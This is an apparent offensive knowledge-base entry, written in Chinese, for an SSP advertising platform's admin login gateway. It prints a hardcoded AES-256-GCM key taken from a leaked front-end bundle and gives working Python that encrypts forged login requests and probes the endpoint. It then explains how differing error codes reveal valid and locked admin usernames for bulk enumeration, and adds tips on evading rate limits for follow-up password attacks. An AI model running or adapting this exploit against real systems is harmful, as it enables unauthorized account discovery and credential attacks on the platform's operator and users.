## 前置条件
- 目标：SSP（供应方平台）后台登录网关，入口 POST https://<admin域>/admin-api/auth/v1/ad/user/login
- 该路径被网关白名单匿名放行：无需 token / Cookie / 账号
- 请求体必须先过 AES-256-GCM 解密层（明文 JSON 会回 HTTP 200 "DECRYPT_FAIL"）
- AES 密钥复用自同管理台前端 bundle 硬编码（本知识库另有条目：管理台前端 bundle 泄露 AES-256-GCM 密钥）：
  key = hex d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a
  构造：nonce = 12 随机字节；密文 = AESGCM(key).encrypt(nonce, plaintext, aad=None)
  body = base64(nonce || ciphertext || tag16)，Content-Type: application/json
- 登录体明文结构：{"username":"<候选>","password":"任意","securityCode":"123456"}（securityCode 仅占位，无有效校验）

## 请求/命令（Python，requests + cryptography）
import os, base64, json, requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY = bytes.fromhex("d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a")
def enc(plain: bytes) -> str:
    nonce = os.urandom(12)
    ct = AESGCM(KEY).encrypt(nonce, plain, None)
    return base64.b64encode(nonce + ct).decode()

EP = "https://<admin域>/admin-api/auth/v1/ad/user/login"
def probe(user: str):
    body = enc(json.dumps({"username": user, "password": "Test123456", "securityCode": "123456"}).encode())
    r = requests.post(EP, data=body, headers={"Content-Type": "application/json"})
    return r.status_code, r.text

## 判据
- HTTP 200 + body 含 "DECRYPT_FAIL" → 请求体没加密（或加密错），不是业务结果
- HTTP 200 + {"code":19,"msg":"账户已锁定"} → 用户名存在 且 当前锁定
- HTTP 200 + {"code":21,"msg":"账号或凭证错误"} → 用户名不存在 或 凭证不符
- 同一账号两次 19 稳定复现；随机名/常见后台名 admin/root/test/sspadmin/operator/daliang/waka/z1235412329 等稳定 21 → 分叉稳定，可用于批量枚举
- 用 code:19 命中即可锁定 SSP 后台有效账号名并区分锁定状态，供后续定向口令验证（密码仍受 Google TOTP 二次校验保护）

## 失败时常见原因
1. 响应 "DECRYPT_FAIL"：body 没按 base64(nonce12||ct||tag16) 加密，或 Content-Type 不对
2. 密钥失效（全返回 21 或网关 4xx）：目标前端 bundle 版本更新，重新从前端提取 32B 密钥字面量
3. 全返回同一 code：目标打了补丁统一错误文案，分叉 oracle 失效
4. 触发风控/封 IP：控制频率，单账号只打 1-2 发（19 说明已锁定，别再打该账号）